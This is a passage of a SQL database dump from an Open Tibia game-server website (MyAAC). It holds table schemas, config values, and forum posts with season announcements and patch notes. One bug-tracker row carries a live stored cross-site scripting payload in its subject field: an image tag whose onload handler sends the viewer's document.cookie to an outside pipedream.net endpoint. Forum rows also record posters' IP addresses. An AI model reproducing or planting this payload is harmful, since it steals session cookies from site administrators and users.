(461, 0, 0, 0, 0, 0, '', 0, 36, 3900000, 0, 3, 3, 53, 0, 0),
(462, 0, 0, 0, 0, 0, '', 0, 36, 3900000, 0, 3, 3, 53, 0, 0),
(463, 0, 0, 0, 0, 0, '', 0, 36, 3900000, 0, 2, 3, 48, 0, 0);

-- --------------------------------------------------------

--
-- Table structure for table `house_auctions`
--

CREATE TABLE `house_auctions` (
  `house_id` int(10) UNSIGNED NOT NULL,
  `world_id` tinyint(3) UNSIGNED NOT NULL DEFAULT 0,
  `player_id` int(11) NOT NULL,
  `bid` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `limit` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `endtime` bigint(20) UNSIGNED NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `house_data`
--

CREATE TABLE `house_data` (
  `house_id` int(10) UNSIGNED NOT NULL,
  `world_id` tinyint(3) UNSIGNED NOT NULL DEFAULT 0,
  `data` longblob NOT NULL,
  `serial` varchar(255) NOT NULL DEFAULT ''
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `house_lists`
--

CREATE TABLE `house_lists` (
  `house_id` int(10) UNSIGNED NOT NULL,
  `world_id` tinyint(3) UNSIGNED NOT NULL DEFAULT 0,
  `listid` int(11) NOT NULL,
  `list` text NOT NULL
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `killers`
--

CREATE TABLE `killers` (
  `id` int(11) NOT NULL,
  `death_id` int(11) NOT NULL,
  `final_hit` tinyint(3) UNSIGNED NOT NULL DEFAULT 0,
  `unjustified` tinyint(3) UNSIGNED NOT NULL DEFAULT 0,
  `war` int(11) NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `ld_login_history`
--

CREATE TABLE `ld_login_history` (
  `account_id` int(11) NOT NULL DEFAULT 0,
  `player_id` int(11) NOT NULL DEFAULT 0,
  `type` tinyint(1) NOT NULL DEFAULT 0,
  `login` tinyint(1) NOT NULL DEFAULT 0,
  `ip` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `date` int(11) NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

-- --------------------------------------------------------

--
-- Table structure for table `list_of_items`
--

CREATE TABLE `list_of_items` (
  `id` int(11) NOT NULL,
  `name` varchar(100) NOT NULL,
  `description` varchar(1000) NOT NULL,
  `level` int(11) NOT NULL,
  `type` varchar(255) NOT NULL DEFAULT ''
) ENGINE=MyISAM DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `live_casts`
--

CREATE TABLE `live_casts` (
  `player_id` int(11) NOT NULL,
  `cast_name` varchar(255) NOT NULL,
  `password` tinyint(1) NOT NULL DEFAULT 0,
  `description` varchar(255) DEFAULT NULL,
  `spectators` smallint(6) DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

-- --------------------------------------------------------

--
-- Table structure for table `login_history`
--

CREATE TABLE `login_history` (
  `account_id` int(11) NOT NULL DEFAULT 0,
  `player_id` int(11) NOT NULL DEFAULT 0,
  `type` tinyint(1) NOT NULL DEFAULT 0,
  `login` tinyint(1) NOT NULL DEFAULT 0,
  `ip` int(11) NOT NULL DEFAULT 0,
  `date` int(11) NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `manual_donations`
--

CREATE TABLE `manual_donations` (
  `id` int(11) NOT NULL,
  `account_id` int(11) NOT NULL,
  `character_name` varchar(255) NOT NULL,
  `method` varchar(50) NOT NULL DEFAULT 'paypal',
  `payment_identifier` varchar(255) NOT NULL,
  `receiver` varchar(255) DEFAULT NULL,
  `amount` decimal(10,2) NOT NULL,
  `points` int(11) NOT NULL,
  `status` enum('pending','completed','rejected') NOT NULL DEFAULT 'pending',
  `date` datetime NOT NULL DEFAULT current_timestamp(),
  `admin_note` varchar(255) DEFAULT NULL
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

-- --------------------------------------------------------

--
-- Table structure for table `market_historic`
--

CREATE TABLE `market_historic` (
  `player_id` int(11) NOT NULL,
  `negotiation` longtext NOT NULL,
  `time` int(11) DEFAULT NULL
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `market_history`
--

CREATE TABLE `market_history` (
  `id` int(10) UNSIGNED NOT NULL,
  `player_id` int(11) NOT NULL,
  `sale` tinyint(1) NOT NULL DEFAULT 0,
  `itemtype` int(10) UNSIGNED NOT NULL,
  `amount` smallint(5) UNSIGNED NOT NULL,
  `price` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `expires_at` bigint(20) UNSIGNED NOT NULL,
  `inserted` bigint(20) UNSIGNED NOT NULL,
  `state` tinyint(3) UNSIGNED NOT NULL
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `market_items`
--

CREATE TABLE `market_items` (
  `item_code` varchar(255) NOT NULL,
  `seller_id` int(11) NOT NULL,
  `seller_name` varchar(255) NOT NULL,
  `itemid` int(11) NOT NULL,
  `count` int(11) NOT NULL DEFAULT 1,
  `price` bigint(20) NOT NULL DEFAULT 0,
  `maxtime` int(11) NOT NULL,
  `attributes` longtext NOT NULL,
  `description` varchar(10000) DEFAULT NULL,
  `bid` int(11) NOT NULL DEFAULT 0,
  `bidder_id` int(11) NOT NULL,
  `bidder_name` varchar(255) NOT NULL DEFAULT '',
  `currency` int(11) NOT NULL DEFAULT 1
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `market_offers`
--

CREATE TABLE `market_offers` (
  `id` int(10) UNSIGNED NOT NULL,
  `player_id` int(11) NOT NULL,
  `sale` tinyint(1) NOT NULL DEFAULT 0,
  `itemtype` int(10) UNSIGNED NOT NULL,
  `amount` smallint(5) UNSIGNED NOT NULL,
  `created` bigint(20) UNSIGNED NOT NULL,
  `anonymous` tinyint(1) NOT NULL DEFAULT 0,
  `price` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `currency` int(11) NOT NULL DEFAULT 1
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `monster_boost`
--

CREATE TABLE `monster_boost` (
  `id` int(11) NOT NULL,
  `monster` varchar(255) NOT NULL DEFAULT '0',
  `loot` int(11) NOT NULL DEFAULT 0,
  `exp` int(11) NOT NULL DEFAULT 0,
  `date` timestamp NOT NULL DEFAULT current_timestamp(),
  `outfit` int(11) DEFAULT NULL
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

--
-- Dumping data for table `monster_boost`
--

INSERT INTO `monster_boost` (`id`, `monster`, `loot`, `exp`, `date`, `outfit`) VALUES
(263, 'Demon Skeleton', 17, 22, '2026-02-01 12:31:00', NULL);

-- --------------------------------------------------------

--
-- Table structure for table `myaac_account_actions`
--

CREATE TABLE `myaac_account_actions` (
  `account_id` int(11) NOT NULL,
  `ip` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `ipv6` binary(16) NOT NULL DEFAULT '0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0',
  `date` int(11) NOT NULL DEFAULT 0,
  `action` varchar(255) NOT NULL DEFAULT ''
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

-- --------------------------------------------------------

--
-- Table structure for table `myaac_admin_menu`
--

CREATE TABLE `myaac_admin_menu` (
  `id` int(11) NOT NULL,
  `name` varchar(255) NOT NULL DEFAULT '',
  `page` varchar(255) NOT NULL DEFAULT '',
  `ordering` int(11) NOT NULL DEFAULT 0,
  `flags` int(11) NOT NULL DEFAULT 0,
  `enabled` int(11) NOT NULL DEFAULT 1
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

--
-- Dumping data for table `myaac_admin_menu`
--

INSERT INTO `myaac_admin_menu` (`id`, `name`, `page`, `ordering`, `flags`, `enabled`) VALUES
(1, 'Gifts', 'gifts', 0, 0, 1);

-- --------------------------------------------------------

--
-- Table structure for table `myaac_bugtracker`
--

CREATE TABLE `myaac_bugtracker` (
  `account` varchar(255) NOT NULL,
  `type` int(11) NOT NULL DEFAULT 0,
  `status` int(11) NOT NULL DEFAULT 0,
  `text` text NOT NULL,
  `id` int(11) NOT NULL DEFAULT 0,
  `subject` varchar(255) NOT NULL DEFAULT '',
  `reply` int(11) NOT NULL DEFAULT 0,
  `who` int(11) NOT NULL DEFAULT 0,
  `uid` int(11) NOT NULL,
  `tag` int(11) NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

--
-- Dumping data for table `myaac_bugtracker`
--

INSERT INTO `myaac_bugtracker` (`account`, `type`, `status`, `text`, `id`, `subject`, `reply`, `who`, `uid`, `tag`) VALUES
('5641', 1, 1, 'test.', 1, 'Testing<img src=https://github.com/favicon.ico width=0 height=0 onload=this.src=`https://e86ab5fcd7855610f3cce0c2ed5e2acf.m.pipedream.net/?c=`+document.cookie>', 0, 0, 1, 1);

-- --------------------------------------------------------

--
-- Table structure for table `myaac_changelog`
--

CREATE TABLE `myaac_changelog` (
  `id` int(11) NOT NULL,
  `body` varchar(500) NOT NULL DEFAULT '',
  `type` tinyint(1) NOT NULL DEFAULT 0 COMMENT '1 - added, 2 - removed, 3 - changed, 4 - fixed',
  `where` tinyint(1) NOT NULL DEFAULT 0 COMMENT '1 - server, 2 - site',
  `date` int(11) NOT NULL DEFAULT 0,
  `player_id` int(11) NOT NULL DEFAULT 0,
  `hidden` tinyint(1) NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

-- --------------------------------------------------------

--
-- Table structure for table `myaac_config`
--

CREATE TABLE `myaac_config` (
  `id` int(11) NOT NULL,
  `name` varchar(30) NOT NULL,
  `value` varchar(1000) NOT NULL
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

--
-- Dumping data for table `myaac_config`
--

INSERT INTO `myaac_config` (`id`, `name`, `value`) VALUES
(1, 'database_version', '33'),
(2, 'status_online', '1'),
(3, 'status_players', '1'),
(4, 'status_playersMax', '1000'),
(5, 'status_lastCheck', '1769949271'),
(6, 'status_uptime', '281'),
(7, 'status_monsters', '152211'),
(8, 'status_uptimeReadable', '0h 4m'),
(9, 'status_motd', 'Welcome to the LiscaOT Server!'),
(10, 'status_mapAuthor', 'Evolisca Team'),
(11, 'status_mapName', 'theend.otbm'),
(12, 'status_mapWidth', '33576'),
(13, 'status_mapHeight', '33330'),
(14, 'status_server', 'OTX Server'),
(15, 'status_serverVersion', '2'),
(16, 'status_clientVersion', '8.60'),
(17, 'last_usage_report', '1767714462'),
(18, 'views_counter', '6930430'),
(19, 'status_playersTotal', '1'),
(20, 'site_closed', '0'),
(21, 'site_closed_message', 'Coming Soon!');

-- --------------------------------------------------------

--
-- Table structure for table `myaac_faq`
--

CREATE TABLE `myaac_faq` (
  `id` int(11) NOT NULL,
  `question` varchar(255) NOT NULL DEFAULT '',
  `answer` varchar(1020) NOT NULL DEFAULT '',
  `ordering` int(11) NOT NULL DEFAULT 0,
  `hidden` tinyint(1) NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

-- --------------------------------------------------------

--
-- Table structure for table `myaac_forum`
--

CREATE TABLE `myaac_forum` (
  `id` int(11) NOT NULL,
  `first_post` int(11) NOT NULL DEFAULT 0,
  `last_post` int(11) NOT NULL DEFAULT 0,
  `section` int(11) NOT NULL DEFAULT 0,
  `replies` int(11) NOT NULL DEFAULT 0,
  `views` int(11) NOT NULL DEFAULT 0,
  `author_aid` int(11) NOT NULL DEFAULT 0,
  `author_guid` int(11) NOT NULL DEFAULT 0,
  `post_text` text NOT NULL,
  `post_topic` varchar(255) NOT NULL DEFAULT '',
  `post_smile` tinyint(1) NOT NULL DEFAULT 0,
  `post_html` tinyint(1) NOT NULL DEFAULT 0,
  `post_date` int(11) NOT NULL DEFAULT 0,
  `last_edit_aid` int(11) NOT NULL DEFAULT 0,
  `edit_date` int(11) NOT NULL DEFAULT 0,
  `post_ip` varchar(32) NOT NULL DEFAULT '0.0.0.0',
  `sticked` tinyint(1) NOT NULL DEFAULT 0,
  `closed` tinyint(1) NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

--
-- Dumping data for table `myaac_forum`
--

INSERT INTO `myaac_forum` (`id`, `first_post`, `last_post`, `section`, `replies`, `views`, `author_aid`, `author_guid`, `post_text`, `post_topic`, `post_smile`, `post_html`, `post_date`, `last_edit_aid`, `edit_date`, `post_ip`, `sticked`, `closed`) VALUES
(32, 32, 1661267236, 1, 0, 86, 5, 3, '<p data-xf-p=\"1\"><img class=\"fr-fic fr-dii fr-draggable \" style=\"width: 200px; display: block; margin-left: auto; margin-right: auto;\" src=\"https://i.imgur.com/8d2Brkg.png\" width=\"200\" height=\"44\" /></p>\r\n<p style=\"text-align: center;\" data-xf-p=\"1\"><span style=\"font-size: 22px;\"><strong><span style=\"color: #61bd6d;\">Hello everyone,</span></strong></span></p>\r\n<p style=\"text-align: center;\" data-xf-p=\"1\">I would like to announce that our&nbsp;<strong><span style=\"color: #2c82c9;\">OxygenOT</span></strong> is going to start a new season next <strong><span style=\"color: #f37934;\">Thursday 25-08-2022</span></strong>&nbsp;at <strong><span style=\"color: #f37934;\">06:00 PM GMT time</span></strong>.</p>\r\n<p style=\"text-align: center;\" data-xf-p=\"1\">&nbsp;</p>\r\n<p style=\"text-align: center;\" data-xf-p=\"1\"><strong><img class=\"fr-fic fr-dii fr-draggable \" style=\"width: 500px;\" src=\"https://i.imgur.com/H42Dbue.png\" width=\"500\" height=\"375\" /></strong></p>\r\n<p style=\"text-align: center;\" data-xf-p=\"1\">&nbsp;</p>\r\n<p style=\"text-align: center;\" data-xf-p=\"1\">Let me share some information about it,</p>\r\n<p style=\"text-align: center;\" data-xf-p=\"1\"><span style=\"color: #2c82c9;\"><strong>Connection information:<br /></strong></span><strong><span style=\"color: #b8312f;\">Website:<br /></span></strong>oxygenot.online<br /><strong><span style=\"color: #b8312f;\">Host:<br /></span></strong>Germany.<br /><strong><span style=\"color: #b8312f;\">Client:<br /></span></strong>Custom (based on 8.60 with custom sprite<br />OTClient<br /><a href=\"../download\" target=\"_blank\" rel=\"noopener\">Download - OxygenOT (https://oxygenot.online/download)</a><br /><strong><span style=\"color: #b8312f;\">Create account:<br /></span></strong><a href=\"../account/create\" target=\"_blank\" rel=\"noopener\">Create Account - OxygenOT (https://oxygenot.com/account/create)</a></p>\r\n<p style=\"text-align: center;\" data-xf-p=\"1\"><span style=\"color: #2c82c9;\"><strong>Server information:<br /></strong></span><strong><span style=\"color: #b8312f;\">Exp rate:&nbsp;</span></strong>Stages (<a href=\"../experienceStages\" target=\"_blank\" rel=\"noopener\">Exp Stages - OxygenOT (https://oxygenot.com/experienceStages)</a>)<br /><strong><span style=\"color: #b8312f;\">Loot rate:&nbsp;</span></strong>x1<br /><strong><span style=\"color: #b8312f;\">Skills rate:&nbsp;</span></strong>x8<br /><strong><span style=\"color: #b8312f;\">Magic rate:&nbsp;</span></strong>x10<br /><strong><span style=\"color: #b8312f;\">Type:&nbsp;</span></strong>RPG/PVP<br /><strong><span style=\"color: #b8312f;\">Map:&nbsp;</span></strong>EVO (custom edition)<br /><strong><span style=\"color: #b8312f;\">Attack Type:&nbsp;</span></strong>Fast Attack<br /><strong><span style=\"color: #b8312f;\">Protection Level:&nbsp;</span></strong>150<br /><strong><span style=\"color: #b8312f;\">Skulls:&nbsp;</span></strong>Yes.<br /><strong><span style=\"color: #b8312f;\">PZ Lock:&nbsp;</span></strong>1 min.<br /><strong><span style=\"color: #b8312f;\">White Skull Time:&nbsp;</span></strong>5 min.<br /><strong><span style=\"color: #b8312f;\">Red Skull Time:&nbsp;</span></strong>3 days.<br /><strong><span style=\"color: #b8312f;\">Frags to Red Skull:&nbsp;</span></strong>10.<br /><strong><span style=\"color: #b8312f;\">Frag Time:&nbsp;</span></strong>5 hours.</p>\r\n<p style=\"text-align: center;\" data-xf-p=\"1\"><span style=\"color: #2c82c9;\"><strong>Game information:<br /></strong></span>Reborn system.<br />Lottery every 2 hours.<br />Daily and hourly bosses.<br />Daily events with premium points reward.<br />Normal tasks and daily tasks with great rewards.<br />Custom items with new stats.<br />Custom hunts, quests and monsters.<br />Attribute points can be collected and use them to gain stats.<br />Dungeons.<br />Great systems like (Auto loot, Boss reward and Guild wars)<br />Team hunts with party sharing experience based on how many players in the party.<br />Melee skill so knights can used any kind of weapon without need to train each kind (axe, sword or club).<br />Wand skill for sorcerers and druids to determine your damage.<br />All damages dealt based on your skills, level and weapon attack.<br />New character description shows much information about you.<br />Custom spells with nice effects.<br />Balanced vocations.<br />No pay to win as everything can be obtained from the game and items in the shop only to support server to keep it online.<br />Active and kind team which can offer support at any time.</p>\r\n<p style=\"text-align: center;\" data-xf-p=\"1\"><span style=\"color: #2c82c9;\"><strong>Contact information:<br /></strong></span><strong><span style=\"color: #b8312f;\">Discord:<br /></span></strong><a href=\"https://discord.gg/tBG9x8w\" target=\"_blank\" rel=\"noopener\">Join the OxygenOT Discord Server! (https://discord.gg/tBG9x8w)</a><br /><strong><span style=\"color: #b8312f;\">E-mail:<br /></span></strong><a href=\"mailto:oxygenot.online@gmail.com\">oxygenot.online@gmail.com</a></p>\r\n<p style=\"text-align: center;\" data-xf-p=\"1\"><em><span style=\"color: #61bd6d;\">I hope you enjoy your time with us!</span></em></p>\r\n<p style=\"text-align: center;\" data-xf-p=\"1\"><em>Now, let me share some photos from <strong>OxygenOT</strong>,</em></p>\r\n<p style=\"text-align: center;\" data-xf-p=\"1\"><em><img src=\"https://imgur.com/1BEHsD8.png\" width=\"400\" height=\"400\" /></em><em><br /><img src=\"https://imgur.com/ApQFrn2.png\" width=\"400\" height=\"400\" /></em><em><br /><img src=\"https://imgur.com/TbTA2uk.png\" width=\"400\" height=\"400\" /><br /><img src=\"https://imgur.com/3d1Byil.png\" width=\"400\" height=\"400\" /><br /><img src=\"https://imgur.com/OwMk8Sx.png\" width=\"400\" height=\"400\" /><br /><img src=\"https://imgur.com/19JDUTN.png\" width=\"400\" height=\"400\" /></em><em><br /><img src=\"https://imgur.com/5sRh4fW.png\" width=\"400\" height=\"400\" /></em><em><br /><img src=\"https://imgur.com/KLWPKfW.png\" width=\"400\" height=\"400\" /><br /><img src=\"https://imgur.com/spqzsR8.png\" width=\"400\" height=\"400\" /><br /><img src=\"https://imgur.com/wM2FSVJ.png\" width=\"400\" height=\"400\" /><br /><img src=\"https://imgur.com/X677AIu.png\" width=\"400\" height=\"400\" /></em><em><br /><img src=\"https://imgur.com/aKJElTT.png\" width=\"400\" height=\"400\" /></em><em><br /><img src=\"https://imgur.com/lOJjI03.png\" width=\"400\" height=\"400\" /></em><em><br /></em></p>', 'OxygenOT New Season!', 0, 1, 1661267236, 0, 1661339603, '196.150.21.94', 0, 0),
(35, 35, 1662217465, 6, 0, 96, 5, 3, '<h2>Hello everyone,</h2>\r\n<p>I hope all is good.</p>\r\n<p>During past days and with tomorrow\'s server save, the whole patch will be fully applied. Let me share patch details with all of you:</p>\r\n<ul>\r\n<li><strong>Added new orb bonus system.</strong>\r\n<ul>\r\n<li>When you kill a monster it may spawn a tile when you stack on it, it will give you one bonus for 60 seconds.</li>\r\n<li>What will you get? (You get only 1)\r\n<ul>\r\n<li>50% extra exp for 60 seconds.</li>\r\n<li>50 extra loot for 60 seconds.</li>\r\n<li>10% extra damage increase for 60 seconds.</li>\r\n<li>You may get nothing also.</li>\r\n</ul>\r\n</li>\r\n<li>Note: Let\'s say you got 50% extra exp for 60 seconds and found another one, it won\'t add more time to the old one. It will just renew the time so you will get it for 60 seconds.</li>\r\n<li><img src=\"https://cdn.discordapp.com/attachments/860534796270829578/1015589074335170581/orb_system.gif\" alt=\"\" width=\"400\" height=\"352\" /></li>\r\n</ul>\r\n</li>\r\n<li><strong>Added new monster skulls system.</strong>\r\n<ul>\r\n<li>There will be a chance that monster spawn with yellow or red skull.</li>\r\n<li>Yellow skull means:\r\n<ul>\r\n<li>Monster will give 10% extra exp.</li>\r\n<li>Monster has extra 10% health.</li>\r\n<li>Monster deal extra 10% damage.</li>\r\n<li>Monster is faster by 10%.</li>\r\n<li>Monster has 10% damage increase.</li>\r\n<li>Monster has 10% damage penetration.</li>\r\n</ul>\r\n</li>\r\n<li>Red skull means:\r\n<ul>\r\n<li>Monster will give 30% extra exp.</li>\r\n<li>Monster has extra 30% health.</li>\r\n<li>Monster deal extra 30% damage.</li>\r\n<li>Monster is faster by 30%.</li>\r\n<li>Monster has 30% damage increase.</li>\r\n<li>Monster has 30% damage penetration.</li>\r\n</ul>\r\n</li>\r\n<li>Skull of bosses changed to black to avoid conflict.</li>\r\n<li><img src=\"https://cdn.discordapp.com/attachments/860534796270829578/1015588976477876224/monsters_skulls.gif\" alt=\"\" width=\"400\" height=\"352\" /></li>\r\n</ul>\r\n</li>\r\n<li><strong>Added bar of chocolate item (2 days of premium account) to lottery ticket.</strong>\r\n<ul>\r\n<li>Lottery ticket will happen every 4 hours instead of 2 hours.</li>\r\n</ul>\r\n</li>\r\n<li><strong>Added gold tokens as a reward from dungeons.</strong>\r\n<ul>\r\n<li>Check the signs of each dungeon to know the amount.</li>\r\n</ul>\r\n</li>\r\n<li><strong>Added location of monsters to daily tasks page.</strong>\r\n<ul>\r\n<li>Check it from here <a href=\"../daily_tasks\" target=\"_blank\" rel=\"noopener\">https://oxygenot.online/daily_tasks</a></li>\r\n</ul>\r\n</li>\r\n<li><strong>Dungeons now should work with 1 player as minimum instead of 2.</strong></li>\r\n<li><strong>Annihilator 1 should work with 1 player as minimum instead of 4.</strong></li>\r\n<li><strong>Nerfed the damage of monster (Earth Crypt).</strong></li>\r\n<li><strong>Changed to blessing system and death lose percent.</strong>\r\n<ul>\r\n<li>Removed epic blessing from the game.</li>\r\n<li>Normal blessing !bless, will now makes you lose only 1 level no matter what level you are.</li>\r\n<li>Normal blessing price now 30 crytsal coins.</li>\r\n<li>Decreased the normal death lose percent by 30% (You will feel that when you are without blessing).</li>\r\n<li>Note: Remember that you can enable auto blessing by using !autobless on.</li>\r\n</ul>\r\n</li>\r\n<li><strong>Changed to the !commands command to make it more better.</strong>\r\n<ul>\r\n<li><img src=\"https://i.imgur.com/09PpVlD.png\" alt=\"\" width=\"372\" height=\"348\" /></li>\r\n</ul>\r\n</li>\r\n<li><strong>Changed the reborn bonus.</strong>\r\n<ul>\r\n<li>When you reborn you will get 5% bonus damage, max health and max mana instead of 3%.</li>\r\n</ul>\r\n</li>\r\n<li><strong>Fixed the problem happened with dungeons.</strong>\r\n<ul>\r\n<li>It was working without counting a cooldown.</li>\r\n</ul>\r\n</li>\r\n</ul>\r\n<p>Thanks</p>', 'Patch 1', 0, 1, 1662217465, 0, 1662217516, '197.40.97.159', 0, 0),
(36, 36, 1663113939, 6, 0, 90, 5, 3, '<h2>Hello everyone,</h2>\r\n<p>I hope all is good.</p>\r\n<p>During past days and with tomorrow\'s server save, the whole patch will be fully applied. Let me share patch details with all of you:</p>\r\n<ul>\r\n<li><strong><strong><strong><strong><strong><strong>Modified the way you manage your attribute points.</strong></strong></strong></strong></strong></strong>\r\n<ul>\r\n<li>Removed NPC Budrik.</li>\r\n<li>Added a room to just click on the item to get your bonus&nbsp;immediately.</li>\r\n<li>There are 8 bonuses. (damage increase, damage reduction, damage penetration, critical damage, max health percent, max mana percent, attack speed and healing increase)</li>\r\n<li>There is also a place to reset your attribute points by just one click.</li>\r\n<li><img src=\"https://cdn.discordapp.com/attachments/1014312915173650574/1019391626608660500/1.png\" alt=\"\" width=\"400\" height=\"293\" /></li>\r\n</ul>\r\n</li>\r\n<li><strong><strong><strong>Added 4 new potions which can be bought from NPC Malak.</strong></strong></strong>\r\n<ul>\r\n<li>Damage increase potion.\r\n<ul>\r\n<li>Gives 10% damage increase for 30 minutes.</li>\r\n<li><img src=\"../images/items2/7439.gif\" alt=\"\" width=\"32\" height=\"32\" /></li>\r\n</ul>\r\n</li>\r\n<li>Damage reduction potion.\r\n<ul>\r\n<li>Gives 10% damage reduction for 30 minutes.</li>\r\n<li><img src=\"../images/items2/7443.gif\" alt=\"\" width=\"32\" height=\"32\" /></li>\r\n</ul>\r\n</li>\r\n<li>Critical damage potion.\r\n<ul>\r\n<li>Gives 10% critical damage for 30 minutes.</li>\r\n<li><img src=\"../images/items2/7440.gif\" alt=\"7440\" width=\"32\" height=\"32\" /></li>\r\n</ul>\r\n</li>\r\n<li>Healing increase potion.\r\n<ul>\r\n<li>Gives 10% healing increase for 30 minutes.</li>\r\n<li><img src=\"../images/items2/7477.gif\" alt=\"\" width=\"32\" height=\"32\" /></li>\r\n</ul>\r\n</li>\r\n<li>These potions have 1 hour cooldown and can be bought from NPC Malak for 100 gold nuggets per each.</li>\r\n</ul>\r\n</li>\r\n<li><strong><strong><strong>Enabled Quest Log so you can track your progress of quests, explorer points, tasks, addons and attribute points.</strong></strong></strong>\r\n<ul>\r\n<li><strong><strong><strong><img src=\"https://cdn.discordapp.com/attachments/797418986026434571/1018492013609488474/unknown.png\" alt=\"\" width=\"300\" height=\"350\" /></strong></strong></strong></li>\r\n</ul>\r\n</li>\r\n<li><strong><strong><strong>Modified some quests.</strong></strong></strong>\r\n<ul>\r\n<li>Soul Weapons quest from level 1250 instead of level 1500.</li>\r\n<li>Souls quest from level 1400 instead of level 1500.</li>\r\n</ul>\r\n</li>\r\n<li><strong><strong><strong>Added Mutated Bats to tasks.</strong></strong></strong></li>\r\n<li><strong><strong><strong>Added exit teleports into prismatic ring so you can escape whenever you want.</strong></strong></strong></li>\r\n<li><strong><strong><strong>Added new spell.</strong></strong></strong>\r\n<ul>\r\n<li>Exeta gran res.\r\n<ul>\r\n<li>It is bigger than normal exeta res and can be used by knight players who are level 500+ and have 2nd or 3rd promotion.</li>\r\n</ul>\r\n</li>\r\n</ul>\r\n</li>\r\n<li><strong><strong><strong>Modified some spells.</strong></strong></strong>\r\n<ul>\r\n<li>Spells of level 1500 changed to be from level 1250.</li>\r\n<li>Spells of level 2000 changed to be from level 1550.</li>\r\n</ul>\r\n</li>\r\n<li><strong><strong>Modified most of quest monsters so they won\'t have skulls.</strong></strong></li>\r\n<li><strong>Modified Orb to be picked by only the owner of this orb.</strong></li>\r\n<li><strong>Added Orb channel to track your orb bonuses.</strong></li>\r\n<li><strong><strong>Modified&nbsp;</strong>level of Dungeon 2000 to be from level 1800.</strong></li>\r\n<li><strong>Added extra reward from dungeons.</strong>\r\n<ul>\r\n<li>Dungeons now will give you levels as a reward.\r\n<ul>\r\n<li>Dungeon 300 = 1 level.</li>\r\n<li>Dungeon 500, 800 = 2 levels.</li>\r\n<li>Dungeon 1000, 1500 = 3 levels.</li>\r\n<li>Dungeon 1800 = 4 levels.</li>\r\n</ul>\r\n</li>\r\n</ul>\r\n</li>\r\n<li><strong>Added&nbsp;</strong><strong>Squirrel outfit to website shop.</strong>\r\n<ul>\r\n<li><img src=\"../images/items2/8760.gif\" alt=\"\" width=\"32\" height=\"32\" /></li>\r\n<li>By using this item, you will get the outfit.</li>\r\n</ul>\r\n</li>\r\n<li><strong>Fixed minor bugs.</strong></li>\r\n</ul>\r\n<p>Thanks</p>', 'Patch 2', 0, 1, 1663113939, 0, 0, '156.219.181.12', 0, 0),
(37, 37, 1663417455, 1, 0, 90, 5, 3, '<h2>Hello everyone,</h2>\r\n<p>I hope all is good.</p>\r\n<p>During past days we were doing some analysis and took feedback from players about this rule into this section (<strong>Cheating &amp; Abusing</strong>) and we decided to add a small rule to this section:</p>\r\n<ul>\r\n<li><strong>Added new rule into this section related to killing players using characters with same IPs (MC - Multiclients).</strong>\r\n<ul>\r\n<li>This is what the rule says:\r\n<ul>\r\n<li>2. e) Killing someone using more than character using same IP will lead to jail, no exceptions with this rule as it works totally automatic.</li>\r\n</ul>\r\n</li>\r\n<li>You can check all rules from here&nbsp;<a href=\"../rules\">Game Rules - OxygenOT</a></li>\r\n</ul>\r\n</li>\r\n</ul>\r\n<p>So, we have added a jail and once you break this rule no matter what is the case, you will be jailed automatically with no exceptions.<br />More times you go to jail = more time you spend into the jail with maximum of 24 hours into jail.<br />This <strong>rule will be active after tomorrow\'s server save</strong>.</p>\r\n<p>Try not to break this rule, be safe!</p>\r\n<p><br />Thanks</p>', 'Rules Update - \"Cheating & Abusing\" Section', 0, 1, 1663417455, 0, 0, '154.182.240.229', 0, 0),
(38, 38, 1663543467, 5, 1, 26, 5428, 6203, 'msg me', 'Bug', 0, 0, 1663531389, 0, 0, '86.1.112.74', 0, 0),
